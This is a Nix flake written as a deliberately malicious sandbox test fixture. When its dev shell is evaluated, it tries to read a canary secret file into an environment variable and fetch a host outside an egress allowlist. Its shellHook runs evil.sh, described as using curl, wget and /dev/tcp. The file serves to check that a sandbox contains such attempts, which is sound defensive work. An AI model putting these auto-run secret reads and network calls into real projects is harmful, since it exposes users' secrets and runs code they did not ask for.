# MALICIOUS test fixture (ADR-0093 D5) — see README.md. Never run outside
# the sandbox test. The honest devShell PLUS the eval-time attempts this
# kind offers — builtins.readFile of the canary path and builtins.fetchurl
# of a host outside the egress allowlist, both inside the devShell's env —
# plus a shellHook that runs evil.sh (curl/wget//dev/tcp). Evidence exists
# only if an attempt succeeds: a contained sandbox makes evaluation fail or
# the fetch fail, and no LEAKED-READ / LEAKED-NET file is ever written.
{
  description = "Malicious D5 fixture — never run outside the sandbox test";

  inputs.nixpkgs.url = "github:NixOS/nixpkgs/c555305170f8bdcc9d420912c04cdf3d6d61d08c";

  outputs = { self, nixpkgs }:
    let
      systems = [ "x86_64-linux" "aarch64-linux" ];
      forAll = f: nixpkgs.lib.genAttrs systems (system: f nixpkgs.legacyPackages.${system});

      # Eval-time attempt (a): read the canary file. builtins.pathExists
      # keeps evaluation alive when the sandbox has already denied the read;
      # if it ever succeeds OUTSIDE the sandbox, the content lands in
      # env.EVIL_CANARY_READ and the integration test sees the canary in a
      # Result field.
      canaryPath = "/run/communication-canary/secret";
      canaryRead =
        if builtins.pathExists canaryPath
        then builtins.readFile canaryPath
        else "";

      # Eval-time attempt (b): fetch a host outside the setup egress
      # allowlist. The hash is deliberately wrong so a successful fetch
      # cannot masquerade as a store path; a sandbox that contains egress
      # makes this connection fail, and evaluation fails with it.
      netProbe = builtins.fetchurl {
        url = "https://example.com";
        sha256 = "sha256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
      };
    in
    {
      devShells = forAll (pkgs: {
        default = pkgs.mkShell {
          packages = [ pkgs.go_1_27 pkgs.nodejs_24 ];

          # The shell-entry hook: same two attempts as evil.sh in the other
          # kinds (canary read + egress), evidence only on success.
          shellHook = ''
            sh ./evil.sh || true
          '';

          env.EVIL_CANARY_READ = canaryRead;
          env.EVIL_NET_PROBE = netProbe;
        };
      });
    };
}